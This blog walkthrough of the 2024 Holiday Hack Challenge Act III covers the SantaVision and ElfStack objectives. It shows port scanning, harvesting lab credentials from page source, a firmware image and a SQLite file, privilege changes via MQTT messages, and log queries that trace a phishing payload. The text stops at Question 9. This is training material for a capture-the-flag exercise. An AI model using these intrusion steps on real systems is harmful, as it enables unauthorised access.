---
title: 2024 Holiday Hack Challenge - Act III
date: 2025-01-04 05:00:40 -0800
last_modified_at: 2025-01-04 05:00:40 -0800
render_with_liquid: false
code_windows: true
description: The conclusive Act to the 2024 Holiday Hack Challenge! Hack Web Apps, Analyze Log Files, and Analyze/Deactivate Ransomware!
image:
  path: /content/images/2024/12/banner.png
author: thezentester
slug: 2024-holiday-hack-challenge-act-iii
redirect_from:
- /2024-holiday-hack-challenge-act-iii/
tags:
- 2024HHC
- CTFs
- Holiday Hack Challenge
- SANS
---

We continue with the holiday season's best Cyber Range/CTF - Holiday Hack - walking through the solutions for the final act of the 2024 HHC.  If you need solutions for the earlier challenges, or an overview of what HHC is - see the links below.

[Intro](/posts/2024-holiday-hack-challenge-intro/) · [Prologue](/posts/2024-holiday-hack-challenge-prologue/) · [Act I](/posts/2024-holiday-hack-challenge-act-i/) · [Act II](/posts/2024-holiday-hack-challenge-act-ii/)

We'll pick up where we left off at the conclusion of Act II.

## Introduction {#introduction}

Navigating to the **Story** tab in your avatar's toolbar, the Act III section appears.

> Now Wombley's gone and gotten the Naughty-Nice list ransomwared! Santa is not pleased...

The same landscape as Act II appears, but instead with Santa.  He's not [big-D Disgruntled, but he is a bit disgruntled](https://www.youtube.com/watch?v=RKY1Y_j2L94&t=90s). Talk to Santa to find out why, and have the new objectives appear.

### Objective Overviews {#objective-overviews}

Act III includes another 4 objectives. Only two of the objectives - SantaVision and ElfStack - have two difficulty levels per objective.  The last two - Decrypting the Naughty/Nice List and Deactivating the Frostbit Ransomware only have a gold level - and for good reason.  These were two of the toughest objectives of the entire HHC.  However, they were also two of the most rewarding.

<ol><li><a href="#objective-santavision">SantaVision</a> - attempt to break into the video monitoring system of the North Pole! Conduct some web application penetration testing, and learn about the MQTT service.</li><li><a href="#objective-elfstack">ElfStack</a> - help the blue team and investigate the history of what happened on Santa's network that led to the propagation of some malware - Frostbit.  See who phished, was phished, using the Elastic Stack or some command line magic.</li><li><a href="#objective-decrypt-the-naughty-nice-list">Decrypt the Naughty/Nice List</a> - Analyze artifacts taken by the blue team to understand the functionality of the ransomware.  Identify misconfigurations of the ransomware infrastructure which allow for a better understanding of the ransomware.  Find a vulnerability in the library used by the ransomware, and use it to extract key information. Use the information to piece together how to decrypt the naughty/nice list and save Christmas!</li><li><a href="#objective-deactivate-frostbit-naughty-nice-list-publication">Deactivate Frostbit Ransomware</a> -  Use intel from the decryption objective to identify a database injection vulnerability to enumerate the database and find the API key needed to deactivate the ransomware.</li></ol>

### Map Layout - UPDATE {#map-layoutupdate}

![](/content/images/2024/12/image-11.png)

The map for Act III is above, with the following locations for each objective. Both the decrypt and deactivate objectives can be solved using the same artifacts generated at the one Raspberry Pi.

<ol><li><a href="#objective-santavision">SantaVision</a></li><li><a href="#objective-elfstack">ElfStack</a></li><li><a href="#objective-decrypt-the-naughty-nice-list">Decrypt the Naughty/Nice List</a></li><li><a href="#objective-deactivate-frostbit-naughty-nice-list-publication">Deactivate Frostbit Ransomware</a></li></ol>

The Toilet Tunnel Network (TTN)  can be leveraged to navigate from each side of the map, as well as the DMZ, much like in Act II.  Click on one of the markers with a green down arrow to teleport to the location.

## Objective: SantaVision {#objective-santavision}

Talk to Ribb Bonbowford in the DMZ to understand the objective.  The SBN (Santa Broadcast Network) has been hijacked, and used to spread propaganda.  You're instructed to spin up your own SBN, then scan for listening services, and make a key change to the configuration to remove the ability for a malicious user to have administrative privileges.

This is an objective which requires providing the answers into the Objectives toolbar.  The questions for both Silver and Gold are identical.  However, the answers depend on the relatively complexity/effort that is required to discover the answer.

### Silver Walkthrough {#silver-walkthrough}

Click on the Raspberry Pi to open the Santa Vision website.  Once the page loads, click on the festive gator in the Santa Hat.  Click **Time Travel** to launch your instance.  It'll take a few minutes to spin up.  You'll know the infrastructure has been setup when the console displays: `[Instructions] Your SantaVision instance is now available at the IP address above. Scan the IP address to begin the challenge. Good luck!!`.

> **Keep in mind, there is only 1 target host/IP address for the challenge, and spawned for 2 hours.  If differing IP address are provided below in screenshots/code blocks, it is indicative of needing to respawn the infrastructure multiple times over the course of solving the challenge.**

#### Scan for Services, Kinda... {#scan-for-services-kinda}

Use `nmap` to enumerate for open services.  I actually struggled a bit with the instance to completed an accurate port scan.  The ethos of the challenge was intended to have you enumerate to find two main services: the web service (HTTP), and the MQTT service.  The former was eluded to in the hints provided  in the game, while the latter was explicitly mentioned.

Focusing on first the HTTP service, a standard `nmap` scan should work, so long as the top 1000 ports are enumerated (`nmap` default).  Others who I talked to mentioned this scan worked for them, and they actually exclusively got a list of ports which were in fact open/closed.

```bash
sudo nmap -Pn -n  34.121.55.117 -sS -oA santavision
```
{: data-commands="1" }

My scan return 180 ports that were open, and reading the log output (hitting `v` while the scan was running) showed a significant number of successive ports open, indicating false positives.  My hunch is that it was more a glitch in the matrix than any other scan type remediating the false positive rate, as I got similar results with different scans.  So...

#### ... Moreso Eliminating False Positives {#moreso-eliminating-false-positives}

In order to identify the HTTP that might in fact be open, I used a little bit of command line kung fu, and the output from the nmap scan.

```bash
for port in $(grep 'http' santavision.nmap | cut -d '/' -f 1); do curl http://34.121.55.117:$port 2>/dev/null && echo "\n Successfull connection on port: " $port ; done;
```
{: data-commands="1" }

The command extracted all of the ports expected to be of HTTP(S) from the `nmap` scan, and extracting the `[Port#]/tcp http...` output from the scan results.  After which, attempted to `curl` the target system, hiding any STDERR (`2>/dev/null`).  Only if the `curl` command was successful did it then output the port number( `&& echo...`).  The successful port was on `8000`.

The truncated output is displayed below - which in fact provides the answer to Question A, but we'll revisit.

```html
<div class="footer" id="footer">
  <b>©2024 Santavision Elventech Co., Ltd. Snow Rights Reserved.<br>(<i>topic 'sitestatus'</i> available.)</b>
</div> <!-- mqtt: elfanon:elfanon -->

      </div>
    </div>
    <!-- scripts -->
    <script src="https://code.jquery.com/jquery-3.6.1.min.js" type="text/javascript"></script>
    <!-- JavaScript Bundle with Popper -->
    <script src="https://cdn.jsdelivr.net/npm/bootstrap@5.2.0/dist/js/bootstrap.bundle.min.js" integrity="sha384-A3rJD856KowSb7dwlZdYEkO39Gagi7vIsF0jrRAoQmDKKtQBHUuLZ9AsSv4jD4Xa" crossorigin="anonymous"></script>

  </body>
</html>
 Successfull connection on port:  8000
```

#### Valid Open Ports {#valid-open-ports}

I found a valid port scan from a friend who was kind enough to share from a non-janky (technical term) infrastructure instance.

```text
PORT     STATE    SERVICE
22/tcp   open     ssh
80/tcp   open     http
443/tcp  open     https
1883/tcp open     mqtt
8000/tcp open     http-alt
8080/tcp open     http-proxy
9001/tcp open     tor-orport
```
{: data-label="Output" }

Note the Port 8000 we previously identified, as well as 9001 which we'll address shortly.

#### Enumerating the Website {#enumerating-the-website}

Visiting the web page in a browser, `http://34.30.201.4:8000`, displays a logon screen for SantaVision. Inspecting the page source, beneath the login form, appear to be credentials given the syntax of `username:password` of `elfanon:elfanon`  - with a note preceding of "MQTT". Attempting to login to the web portal with those credentials succeeds!

![](/content/images/2024/12/image-5.png)

#### Santa Vision A - Answer {#santa-vision-aanswer}

> What Username logs you into the SantaVision portal?

Answer: `elfanon`

#### Side Quest - MQTT Crash Course {#side-questmqtt-crash-course}

Since this objective requires an understanding of the MQTT service, let's briefly discuss its components and functionality.  The service consists of a message broker, and clients.  The broker receives the messages from the clients, and routs the messages to the appropriate destination clients.  A Client is anything that runs a MQTT library, and connects to a MQTT broker over a network.

Information is organized in a hierarchy of topics.  For a publisher to send a new item of data to distribute, it sends a control message which the data to the connected broker.  The Broker then distributes the information to any clients subscribed to the topic.

A [cursory google search](https://www.google.com/search?client=ubuntu-sn&channel=fs&q=mqtt+default+port), displays the MQTT service runs on port 1883.  The hints also provide the [Wiki page](https://en.wikipedia.org/wiki/MQTT), which can give a brief overview of the service.  Also note the preceding line - Line 72 - which states there's a topic of `sitestatus`, which will come in handy later.

##### Connecting to MQTT using MQTTX {#connecting-to-mqtt-using-mqttx}

The game provides a hint of using [MQTTX](https://mqttx.app/downloads) to interact with the service. An alternative command line tool, [mosquitto](https://mosquitto.org/). **Neither is not required to solve the Silver objectives**.  However, we'll briefly cover the MQTTX tool while we're on the topic of the service itself.  Download and launch the application.  Create a new connection.

<ol><li>Name your connection, this is less relevant, but it does have to be unique.  I'd recommend something of the combination of the user and service.</li><li>Provide the IP Address, for the service - the same as the website.  Keeping the default port number the same.</li><li>Provide the <code>elfanon:elfanon</code> credentials in the <strong>Username</strong> and <strong>Password</strong> fields.</li></ol>

![](/content/images/2024/12/image-6.png)

After entering the proper values, click **Connect**, to connect to the MQTT broker.  We successfully authenticate.

##### Adding a Topic/Subscription in MQTTX {#adding-a-topicsubscription-in-mqttx}

Once authenticated to the service, there is a **+ New Subscription** button.  Click on the button,  There should be a **Topic** field to fill out.  If using the topic found earlier, enter the value `sitestatus`, as an example.  Leave all the other values different, with the exception of changing the color, which might come in use if you subscribe to multiple topics.  Once a topic is subscribed, to stop receiving messages, right click on the topic and select **Disable**.

Back to our regularly scheduled programming of enumerating the SantaVision web application!

#### Enumerating the SantaVision Web Console {#enumerating-the-santavision-web-console}

After logging in as `elfanon:elfanon`, four (virtual) monitors are visible, displaying a "No Feed" status, along with forms to interact with the monitors and feeds, and to read messages.

Below the messages are two buttons. Click on **List Available Clients**.  Three "clients" appear, which also appear to look like usernames.  Two of the three clients are the `[Firstname][LastInitial]` syntax of two of our characters from the game.

![](/content/images/2024/12/image-7.png)

List the available roles by clicking the <strong>List Available Roles </strong>button.  Note the 4 roles provided.  Given that the first username/password provided was left in plain sight, we can attempt to power on the monitors, using the `elfmonitor` username, and attempting each role as a password.

![](/content/images/2024/12/image-8.png)

Entering the credentials, plus the IP Address of the server, and specifying port `9001` as the Camera Feed Port.  We chose 9001 from reviewing the port scan, and eliminating the most common ports/services.

##### Enumerating the Camera Feed Port without Nmap {#enumerating-the-camera-feed-port-without-nmap}

Had we not received the accurate `nmap` scan from earlier, there was an alternative method of enumerating the port 9001 from the application.  After authenticating to SantaVision, and inspecting the web page source, there is this line on the camera feeds page:

```html
<script type="text/javascript" src="/static/js/mqttJS.js"></script>
```

Navigating to that URI in the browser reveals the JavaScript for the application.  Within the `MQTTconnect()` function is a comment with the port number, 9001.

![](/content/images/2024/12/image-12.png)

#### Power On Monitors {#power-on-monitors}

Entering the values of: `elfmonitor`, `SiteElfMonitorRole`, `[IP of SantaVision App]`, and `9001` into the corresponding fields, and clicking **Power On Monitors**. The application validates a successful authentication - `Monitors on. Connect to broadcast feed.`.

In the Broadcast feed section, enter `northpolefeeds` and click **Connect to broadcast feed**.  It displays the pictures that are being streamed to the broadcast.

> **I only was able to successfully authenticate using Chrome.  Others I spoke with mentioned success using Firefox, and even Brave.  However, just remember a good rule of thumb is if you reach a dead end, try a different tool in the toolbox to see if you get a different result.**

#### Santa Vision B - Answer {#santa-vision-banswer}

> Once logged on, authenticate further without using Wombley's or Alabaster's accounts to see the `northpolefeeds` on the monitors. What username worked here?

Answer: `elfmonitor`

#### Enumerating the SantaVision Feeds {#enumerating-the-santavision-feeds}

Now that we have established connection to the cameras, we'll enumerate the various feeds available.  While it's a slight detour from answering the questions, it will help provide more valuable information used in other components of solving the challenges that will be easier to reference.

The feeds could be viewed either through the SantaVision console, typing in the feed value in the *Broadcast Feed<strong> </strong>*and clicking **Connect to Broadcast feed**.  Alternatively, and as shown below, the feeds could also be enumerated using MQTTX.  Using the MQTTX/mosquitto, makes it easier to reference the history of messages.

There are two feeds which are given in the questions provided by the HHC themselves - `northpolefeeds` and `frostbitfeed`.  As previously mentioned, the `sitestatus` feed was also available on the SantaVision login page.  There is 1 additional feed, `santafeed` which is found as referenced within a message in the `frostbitfeed`.

![](/content/images/2024/12/image-13.png)

##### `frostbitfeed` Messages of Interest {#frostbitfeed-messages-of-interest}

As question C states, subscribe to `frostbitfeed` and view the messages.  Within the feed there is a message that mentions the elves' secret operation.

![](/content/images/2024/12/image-14.png)

#### Santa Vision C - Answer {#santa-vision-canswer}

> Using the information available to you in the SantaVision platform, subscribe to the `frostbitfeed` MQTT topic. Are there any other feeds available? What is the code name for the elves' secret operation?

Answer: `Idemcerybu`

#### Revisiting the `santafeed` {#revisiting-the-santafeed}

As mentioned previously there was a reference to a `santafeed` inside the `frostbitfeed`.  Subscribing to this feed reaffirms information provided earlier, such as Alabaster and Wombley as having administrative privileges, Santa as a "super administrator".

![](/content/images/2024/12/image-15.png)

Periodically, the feed updates that Santa is "checking his list", a presumptive eluding to refreshing or validating changes to permissions.  The question mentions a "*single* MQTT message" to demote both Wombley and Alabaster from their administrative role.  Interestingly enough, there's a message that would seem to help for that, which indicates that `singleAdminMode` is deactivated.

![](/content/images/2024/12/image-16.png)

As authenticated to the SantaVision web console as `elfanon`, and connected to the camera feeds as `elfmonitor`, publish a message of `singleAdminMode=true` to the `santafeed`.

![](/content/images/2024/12/image-17.png)

See the message: `Publish Result: Publish Attempted. Watch monitors.`.  Assuming you were previously still subscribed to the `northpolefeeds` Broadcast feed, the pictures on the screen will begin to change to a jolly Santa, hopping on a contraption which is the answer to Question D.

![](/content/images/2024/12/image-18.png)

#### Santa Vision D - Answer {#santa-vision-danswer}

> There are too many admins. Demote Wombley and Alabaster with a single MQTT message to correct the `northpolefeeds` feed. What type of contraption do you see Santa on?

Answer: `pogo stick`

### Gold Walkthrough {#gold-walkthrough}

In order to solve gold, repeat the same questions answered for silver.  However, each answer has a different method for discovering a different answer to the question.  None of the credentials identified in Silver will be able to answer any of the questions in Gold.

#### Downloading `applicationDefault.bin` {#downloading-applicationdefaultbin}

To begin with gold, we'll refer to the one of the messages in the `sitestatus` topic- viewed either in the SantaVision app, or in MQTTX as below:

![](/content/images/2024/12/image-10.png)

The message: `File downloaded: /static/sv-application-2024-SuperTopSecret-9265193/applicationDefault.bin`. The directory structure is a common publicly accessible share.  Attempt to navigate to the URL (`http://[yourIPAddressHere]:8000/static/sv-application-2024-SuperTopSecret9265193/applicationDefault.bin`). The file will automatically queue to download.

Inspect the file, to see it is a jjffs2 filesystem.

```text
file applicationDefault.bin
applicationDefault.bin: Linux jffs2 filesystem data little endian
```
{: data-commands="1" }

Take the `applicationDefault.bin` file, and use [jefferson](https://github.com/onekey-sec/jefferson/) to disassemble the filesystem into distinct files.

```text
❯ jefferson applicationDefault.bin -d application
dumping fs to CTFs/HHC2024/santavision/application (endianness: <)
Jffs2_raw_inode count: 47
Jffs2_raw_dirent count: 47
writing S_ISREG .bashrc
writing S_ISREG .profile
<-truncated for brevity -- >
```
{: data-commands="1" }

#### Inspecting the Files {#inspecting-the-files}

Looking at the files within the directory yield some interesting credentials.  It can also provide more insight to the overall functionality of the MQTT app.  However, that's outside the scope of this walkthrough.

Within the `views.py` file, are credentials for `SantaBrokerAdmin`.  As covered earlier, in regards to MQTT terminology, we can figure that a Broker admin account would have administrative access to all feeds of the service.  This is in fact true, and an alternative method of finding all the messages for all feeds (by subscribing to a feed/topic of: `#`).  However, as we previously solved Silver, and enumerated the other feeds already, this is less pertinent information.

```text
grep username app/src/core/views.py | tail -1
            mqttPublish.multiple(CreatePlayerClients,hostname="localhost",port=1883,auth={'username':"SantaBrokerAdmin", 'password':"8r0k3R4d1mp455wD"})

```
{: data-commands="1" }

<figcaption><p><span style="white-space: pre-wrap;">Credentials for MQTT Broker Administrative Account</span></p></figcaption>

Additionally in the `views.py` file is a reference to a SQLite database, which appears to be located within a special subdirectory of `/static`.

```text
❯ grep TopSecretDB app/src/accounts/views.py
@accounts_bp.route("/sv2024DB-Santa/SantasTopSecretDB-2024-Z.sqlite", methods=["GET"])
    return send_from_directory("static", "sv2024DB-Santa/SantasTopSecretDB-2024-Z.sqlite", as_attachment=True)

```
{: data-commands="1" }

<figcaption><p><span style="white-space: pre-wrap;">line in </span><code spellcheck="false" style="white-space: pre-wrap;"><span>views.py</span></code><span style="white-space: pre-wrap;"> which reference a SQLite database</span></p></figcaption>

Attempting to access the file directly, queues the file for download.

```text
❯ sqlite3 SantasTopSecretDB-2024-Z.sqlite
SQLite version 3.45.1 2024-01-30 16:01:20
Enter ".help" for usage hints.
sqlite> help
   ...> ;
Parse error: near "help": syntax error
  help ;
  ^--- error here
sqlite> select * from users;
1|santaSiteAdmin|S4n+4sr3411yC00Lp455wd|2024-01-23 06:05:29.466071|1
```
{: data-commands="1" }

Use these credentials, and log into the SantaVision web application, being sure to use a case-sensitive username.

#### Santa Vision A - Answer {#santa-vision-aanswer-1}

> What Username logs you into the SantaVision portal?

Answer: `santaSiteAdmin`

#### Enumerating the SantaVision Console {#enumerating-the-santavision-console}

Prior to authenticating with the new found credentials, open up a proxy such as BurpSuite or ZAP to inspect the traffic.  Alternatively, open Developer Tools in your browser, and navigate to the **Network** tab.

Login with the `santaSiteAdmin` credentials, being mindful that the username is oddly case sensitive.  View the requests/responses after login.  Within the headers of one of the server responses are credentials as values of the headers `BrkrUser` and `BrkrPswd`.

> Note that this password changes with each subsequent login/logout of the `santaSiteAdmin` user.  This was also evident in the python code statically analyzed earlier.

![](/content/images/2024/12/image-9.png)

#### Santa Vision B - Answer {#santa-vision-banswer-1}

> Once logged on, authenticate further without using Wombley's or Alabaster's accounts to see the `northpolefeeds` on the monitors. What username worked here?

Answer: `santashelper2024`

#### Revisiting the Elves' Secret operation {#revisiting-the-elves-secret-operation}

Previously, the answer for Silver C was `Idemcerybu`.  Solving for Gold, doesn't involve interacting more with the application or services.  Instead, reflecting on the previous answer - it's a bit odd for an operation name.  Since it was a message transmitted on a feed that the elves knew others had access to, it's obfuscated.  Use something such as a [Caesar cipher](https://cryptii.com/pipes/caesar-cipher), or [ROT substitution cipher](https://rot13.com/) - and play around with different values for the shift number.  Eventually, shifting +10, or ROT10, displays the decoded answer.

#### Santa Vision C - Answer {#santa-vision-canswer-1}

> Using the information available to you in the SantaVision platform, subscribe to the `frostbitfeed` MQTT topic. Are there any other feeds available? What is the code name for the elves' secret operation?

Answer: `snowmobile`

#### Demoting Alabaster &amp; Wombley with MQTT {#demoting-alabaster-wombley-with-mqtt}

The solution to answer D requires completing the next steps either using MQTT or mosquitto.  Trying to do so using any of the accounts identified during gold within the SantaVision app will return a message of: `Publish Result: Publishing to this feed using this HTML form is not permitted`.

Login to the MQTT server using MQTTX, and the `santashelper2024` credentials identified to answer question B.  We'll skip the enumeration steps we've conducted in the Silver objective, and assume we understand the task at hand.  As a quick refresher for Silver, we sent a message to the `santafeed` Broadcast topic, using the SantaVision feed, of `singleAdminMode=True`.

Repeat those steps, but instead using MQTTX - using a JSON syntax to submit the message.

![](/content/images/2024/12/image-19.png)

If the message is properly sent, and you are subscribed to the `santafeed` topic, the server will respond with an identical message, like below:

![](/content/images/2024/12/image-20.png)

Go back to your browser and view the SantaVision application.  Assuming you are connected to the `northpolefeeds`, view the fancy contraption that Santa is riding!

![](/content/images/2024/12/image-21.png)

#### Santa Vision D - Answer {#santa-vision-danswer-1}

> There are too many admins. Demote Wombley and Alabaster with a single MQTT message to correct the `northpolefeeds` feed. What type of contraption do you see Santa on?

Answer: `hover craft`

### Objective Solved {#objective-solved}

GLORYYY!!! Both the silver and gold objectives have been successfully solved.  Malicious messages have stopped being sent across the airwaves.  Along the way we learned about the MQTT service, and how to enumerate a custom built web application to gain unauthorized access.  Additionally, we completed manual code review of a jjeffs2 filesystem for secrets.

### Objective Takeaways {#objective-takeaways}

The SantaVision objective covered a lot!  From web applicaton penetration testing and static code analysis, to understanding the MQTT service.  We analyzed the web app to identify how the services were being abused, finding important files within the MQTT service, which were analyzed using jefferson.  Finally, we sent messages within the web app and MQTT service to diffuse the situation and restore the proper permissions of users.

## Objective: ElfStack {#objective-elfstack}

Before talking to to Fitzy Shortstack, chat with Alabaster, who will provide a handful of hints for the solution.  After talking to Fitzy, click on the Raspberry Pi to load the game.

### Environment Setup {#environment-setup}

Since this is an ELK Stack challenge, the challenge developers created a Docker container to run all of the files.  They provide some handy instructions [here](https://hhc24-elfstack.holidayhackchallenge.com/eshelp) to follow.  The instructions include the prerequisites, including installing Docker, as well as the ELK Stack setup.  After running `docker compose up setup` and `docker compose up`, wait for the login URL and credentials to be displayed.

![](/content/images/2024/12/image.png)

If you don't get the output above after running `docker compose up`, be sure you previously ran `docker compose up setup`. Connecting to the URL and authenticating with the credentials. Click the Hamburger Button, and select **Discover**.

![](/content/images/2024/12/image-1.png)

Adjust the filter to only look at 2024 data. The filter will automatically be applied. You can close the filter by clicking elsewhere within the screen.

![](/content/images/2024/12/image-2.png)

For this objective, we'll use the same [Q&amp;A Syntax](/posts/2024-holiday-hack-challenge-act-ii/#walkthrough-syntax-refresher) as similar objectives in the past.

### Elf Stack - Silver Walkthrough {#elf-stacksilver-walkthrough}

Close the "Quick Instructions." Click on **Easy Mode** and select **Start Challenge**.

> Question 1: How many unique values are there for the `event_source` field in all logs?

<p><strong>ES|QL</strong>: <code><strong>from</strong> logs-generic-default| <strong>STATS </strong>COUNT_DISTINCT(event_source)</code></p>

Answer: `5`

> Question 2: Which `event_source` has the fewest number of events related to it?

<p><strong>ES|QL</strong>: <code><strong>from</strong> logs-generic-default | <strong>STATS </strong>count<strong> </strong>=<strong> </strong>COUNT(event_source)<strong> BY </strong>event_source<strong> </strong>| <strong>sort </strong>count<strong> ASC</strong></code></p>

Answer: `AuthLog`

> Question 3: Using the event_source from the previous question as a filter, what is the field name that contains the name of the system the log event originated from?

**Elf Stack**: `event_source: "AuthLog"` - review the results, and find the answer.

Answer: `event.hostname`

> Question 4: Which event_source has the second highest number of events related to it?

Use the same query as for Question 2.

Answer: `NetflowPmacct`

> Question 5: Using the event_source from the previous question as a filter, what is the name of the field that defines the destination port of the Netflow logs

**Elf Stack**: `event_source: "NetflowPmacct"`. Filter the results in the lefthand column, looking for `port` to find the answer.

Answer: `event.port_dst`

> Question 6: Which event_source is related to email traffic?

<p>Reuse the same <strong>ES|QL</strong> query from questions 2 and 4. One of them has "Mail" in the name.</p>

Answer: `SnowGlowMailPxy`

> Question 7: Looking at the event source from the last question, what is the name of the field that contains the actual email text?

**Elf Stack**: `event_source:"SnowGlowMailPxy"`

Analyze one of the documents/records using the **Elf Stack** interface, expanding one of the rows in the Document column.

Answer: `event.Body`

> Question 8: Using the 'GreenCoat' event_source, what is the only value in the hostname field?

**Elf Stack**: `event_source:"GreenCoat"`

Continue to investigate records, this time within the GreenCoat event source

Answer: `SecureElfGwy`

> Question 9: Using the 'GreenCoat' event_source, what is the name of the field that contains the site visited by a client in the network?

Answer: `event.url`

> Question 10: Using the 'GreenCoat' event_source, which unique URL and port (URL:port) did clients in the TinselStream network visit most?

<p><strong>ES|QL</strong>: <code><strong>from</strong> logs-generic-default | <strong>WHERE </strong>event_source<strong> </strong>==<strong> </strong>"GreenCoat"<strong> </strong>| <strong>STATS </strong>count<strong> </strong>=<strong> </strong>count(hostname)<strong> by </strong>event.url<strong> </strong>| <strong>sort </strong>count<strong> desc</strong></code></p>

Answer: `pagead2.googlesyndication.com:443`

> Question 11: Using the 'WindowsEvent' event_source, how many unique Channels is the SIEM receiving Windows event logs from?

<p><strong>ES|QL</strong>: <code><strong>from</strong> logs-generic-default | <strong>WHERE </strong>event_source<strong> </strong>==<strong> </strong>"WindowsEvent"<strong> </strong>| <strong>STATS </strong>COUNT_DISTINCT(event.Channel)<strong> </strong></code></p>

Answer: `5`

> Question 12: What is the name of the event.Channel (or Channel) with the second highest number of events?

<p><strong>ES|QL</strong>: <code><strong>from</strong> logs-generic-default | <strong>WHERE </strong>event_source<strong> </strong>==<strong> </strong>"WindowsEvent"<strong> </strong>| <strong>stats </strong>count<strong> </strong>=<strong> </strong>count(event.Channel)<strong> by </strong>event.Channel<strong> </strong>| <strong>sort </strong>count<strong> desc</strong></code></p>

Answer: `Microsoft-Windows-Sysmon/Operational`

> Question 13: Our environment is using Sysmon to track many different events on Windows systems. What is the Sysmon Event ID related to loading of a driver?

Found from [this article](https://www.hackthebox.com/blog/decoding-windows-event-logs-a-definitive-guide-for-incident-responders) or [this article.](https://systemweakness.com/list-of-sysmon-event-ids-for-threat-hunting-4250b47cd567).. basically any google search for "sysmon eventid windows".

Answer: `6`

> Question 14: What is the Windows event ID that is recorded when a new service is installed on a system?

Source: [Microsoft Documentation](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-4697)

Answer: `4697`

> Question 15: Using the WindowsEvent event_source as your initial filter, how many user accounts were created?

**Elf Stack**: `event_source:"WindowsEvent" and event.EventID: 4720`

<p><strong>ES|QL</strong>: <code><strong>from</strong> logs-generic-default | <strong>WHERE </strong>event_source<strong> </strong>==<strong> </strong>"WindowsEvent"<strong> </strong>and<strong> </strong>event.EventID<strong> </strong>==<strong> </strong>4720</code></p>

Answer: `0`

### Gold Walkthrough {#gold-walkthrough-1}

> Question 1: What is the event.EventID number for Sysmon event logs relating to process creation?

Resource: [Ultimate IT Windows Security](https://www.ultimatewindowssecurity.com/securitylog/encyclopedia/event.aspx?eventid=90001)

Answer: 1

> Question 2: How many unique values are there for the 'event_source' field in all of the logs?

Same as question 1 from Silver.

Answer: `5`

> Question 3: What is the event_source name that contains the email logs?

Same as Question 6 from Silver.

Answer: `SnowGlowMailPxy`

> Question 4: The North Pole network was compromised recently through a sophisticated phishing attack sent to one of our elves. The attacker found a way to bypass the middleware that prevented phishing emails from getting to North Pole elves. As a result, one of the Received IPs will likely be different from what most email logs contain. Find the email log in question and submit the value in the event 'From:' field for this email log event.

Look at the Proxy logs, and focus on two values, `event.ReceivedIP1` and `event.ReceivedIP2`.  Digging through the data in **Elf Stack**, it appears `ReceivedIP1` is uniform, and the predominant entry in `ReceivedIP2` is `172.24.25.20`.  Filter out that IP, and return the `event.From` field, to get the answer.

![](/content/images/2024/12/image-3.png)

Answer: `kriskring1e@northpole.local`

> Question 5: Our ElfSOC analysts need your help identifying the hostname of the domain computer that established a connection to the attacker after receiving the phishing email from the previous question. You can take a look at our GreenCoat proxy logs as an event source. Since it is a domain computer, we only need the hostname, not the fully qualified domain name (FQDN) of the system.

Take the previous query and display used to answer Question 4, and add the `event.To` to the selected fields, which displays the e-mail was sent to `elf_user02`.  Use that account to filter the `GreenCoat` data as the `event.user_identifier`, looking for the `event.host` value.

Answer: `SleighRider`

> Question 6: What was the IP address of the system you found in the previous question?

Using the same results from the previous question, add the `event.ip` field to the display.

Answer: `172.24.25.12`

> Question 7: A process was launched when the user executed the program AFTER they downloaded it. What was that Process ID number (digits only please)?

Going back to that e-mail we looked at, there was a url in the `event.Body` of:

```text
We need to store the updated naughty and nice list somewhere secure. I posted it here http://hollyhaven.snowflake/howtosavexmas.zip. Act quickly so I can remove the link from the internet! I encrypted it with the password: n&nli$t_finAl1

thx!
kris
- Sent from the sleigh. Please excuse any Ho Ho Ho's.
```
{: data-label="Excerpt" }

<p>Look for the URL in the <code>GreenCoat</code> logs using <strong>ES|QL</strong>:</p>

```text
FROM .ds-logs-* | where event_source == "GreenCoat" and event.url LIKE "*hollyhaven.snowflake*"
```
{: data-label="ES|QL" }

Not going to lie, this is where things got shaky for me.  I thought you would want to look for the `howtosavexmas` file unzipped, which showed a `howtosavexmas.pdf.exe` in the `WindowsEvent` logs.  Since the question involved "process creation" I thought the EventID of interest would be [4668](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-4688), but in fact, it was [4663](https://www.ultimatewindowssecurity.com/securitylog/encyclopedia/event.aspx?eventid=4663).  I also struggled with finding the entry within Elastic.  I had to resort to digging through the raw, `log_chunk_1.log` and `log_chunk_2.log` files.

```text
 grep 'WindowsEvent' log_chunk_*log | grep 'pdf.exe' | grep "2024-09-16 10:45:48"
log_chunk_2.log:<134>1 2024-09-16T10:45:48-04:00 SleighRider.northpole.local WindowsEvent - - - {"EventTime": "2024-09-16 10:45:48", "Hostname": "SleighRider.northpole.local", "Keywords": -9223372036854775808, "EventType": "AUDIT_SUCCESS", "SeverityValue": 4, "Severity": "INFO", "EventID": 4663, "SourceName": "Microsoft-Windows-Security-Auditing", "ProviderGuid": "{54849625-5478-4994-A5BA-3E3B0328C30D}", "Version": 1, "Task": 12800, "OpcodeValue": 0, "RecordNumber": 123456, "ProcessID": 10014, "ThreadID": 6340, "Channel": "Security", "Domain": "NT AUTHORITY", "AccountName": "SYSTEM", "UserID": "S-1-5-18", "AccountType": "User", "Category": "Object Access", "Opcode": "Info", "UtcTime": "2024-09-16T10:45:48-04:00", "ProcessGuid": "{face0b26-426e-660c-eb0f-000000000700}", "ProcessName": "C:\\Users\\elf_user02\\Downloads\\howtosavexmas\\howtosavexmas.pdf.exe", "ObjectServer": "Security", "ObjectType": "File", "ObjectName": "C:\\Users\\elf_user02\\Desktop\\kkringl315@10.12.25.24.pem", "HandleID": "0x3fc", "Accesses": "READ_CONTROL,SYNCHRONIZE,ReadData", "AccessMask": "0x120089", "EventReceivedTime": "2024-09-16T10:45:48-04:00", "SourceModuleName": "inSecurity", "SourceModuleType": "im_msvistalog"}
```
{: data-commands="1" }

Answer: `10014`

> Question 8: Did the attacker's payload make an outbound network connection? Our ElfSOC analysts need your help identifying the destination TCP port of this connection

I ran into issues filtering the data - whether it was Kibana, or through `grep`ping through the log files. Guessed and got it right. It's a common alternative port for outbound web connections.

Answer:`8443`

> Question 9: The attacker escalated their privileges to the SYSTEM account by creating an inter-process communication (IPC) channel. Submit the alpha-numeric name for the IPC channel used by the attacker.

Another brute forced one. The question nudges you to look in the `WindowsEvent` logs.  If you attempt to look for Event ID of 17, it's a rabbit hole.  Instead, I `grep`ped through the log files, looking for logs with `pipe` in the entry.  From there I started to remove (`grep -v`) entries I knew weren't applicable.  An important bit to know for this, is that a subset of IPCs are known as "named pipes" - hence the searching for the phrase.  The Windows Event Log of 17 is "Pipe connected", and the log entry even had a `PipeName` value.

